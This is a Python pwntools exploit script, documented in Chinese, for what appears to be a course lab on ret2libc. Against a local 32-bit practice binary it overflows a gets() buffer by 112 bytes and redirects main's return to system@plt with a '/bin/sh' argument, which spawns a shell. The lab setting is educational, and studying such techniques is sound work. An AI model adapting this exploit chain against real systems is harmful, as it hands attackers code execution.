#!/usr/bin/env python3
"""实验 04 ret2libc1 利用脚本。

目标: experiments/04_ret2libc1/ret2libc1
      ELF32 i386, 动态链接, No PIE, No canary, NX enabled (GNU_STACK = RW)。

课件第 39-48 页思路: 二进制里没有 system('/bin/sh') 这样现成的调用, 但:
  - system 出现在动态符号表, 可以走 system@plt (0x08048460);
  - .rodata 里有 "/bin/sh" 字符串 (0x08048720);
  - secure() 虽然存在且调用了 system, 但参数是 "shell!?" (0x0804872b),
    并且 main 从不调用 secure, 所以后门不可达。
因此覆盖 main 的返回地址为 system@plt, 并按 cdecl 约定在栈上摆好
system 的参数, 使其"以为"自己是被正常 call 进来的:

    [padding 0x70][system@plt][占位返回地址]["/bin/sh" 地址]

gdb 实测: main 的 gets 读入 [esp+0x1c] 处的 buf, buf 到返回地址 0x70 = 112。

运行环境: WSL2 Ubuntu 24.04, glibc 2.39, pwntools 4.15.1。
运行方式: python3 exp4.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'i386'
context.log_level = 'info'

BINARY = './ret2libc1'

OFFSET = 0x70            # 112, buf -> main 返回地址
SYSTEM_PLT = 0x08048460  # system@plt
BINSH = 0x08048720       # .rodata 中的 "/bin/sh"

# main 的 leave; ret 之后栈顶布局（从低到高）:
#   system@plt | 占位返回地址 | "/bin/sh"
CHAIN = [
    SYSTEM_PLT,
    0xdeadbeef,   # system 的"返回地址"占位; system 内部用 ret 弹出
    BINSH,        # system 的第一个参数 [esp+4]
]


def exploit(p):
    """对已启动的进程 p 完成 ret2libc1, 返回 payload。"""
    p.recvuntil(b'RET2LIBC >_<')

    payload = b'A' * OFFSET
    for x in CHAIN:
        payload += p32(x)
    log.info(f'payload = {len(payload)} bytes')
    p.sendline(payload)
    return payload


def main():
    p = process(BINARY)
    exploit(p)
    # main 返回后直接进入 system('/bin/sh')。
    p.interactive()


if __name__ == '__main__':
    main()
